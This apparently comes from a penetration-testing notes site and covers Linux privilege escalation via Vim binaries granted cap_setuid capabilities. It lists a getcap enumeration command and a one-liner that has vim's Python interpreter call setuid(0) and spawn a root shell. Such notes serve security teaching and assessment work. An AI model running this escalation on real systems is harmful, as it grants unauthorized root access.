---
title: "Vim Capabilities Abuse | Linux Privilege Escalation"
description: >-
  Capabilities (Vim) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: spinner
layout:
  title:
    visible: true
---

# Vim Capabilities

## What It Is

Linux capabilities split root privileges into granular rights that can be assigned to binaries. Dangerous capabilities such as `cap_setuid+ep`, `cap_dac_read_search+ep`, or file write capabilities can bypass normal user restrictions. This specific page focuses on **Capabilities (Vim)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
getcap -r / 2>/dev/null
```

## Examples
If we filter through the capabilities, vim appears:

```bash
getcap -r / 2>/dev/null
```

We use the [gtfobins](https://gtfobins.github.io/#+capabilities) website for help.

<figure><img src="../../.gitbook/assets/Pasted image 20231126000958.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/Pasted image 20231126001048.png" alt=""><figcaption></figcaption></figure>

```bash
vim -c ':py import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
```

<figure><img src="../../.gitbook/assets/Pasted image 20231126001206.png" alt=""><figcaption></figcaption></figure>
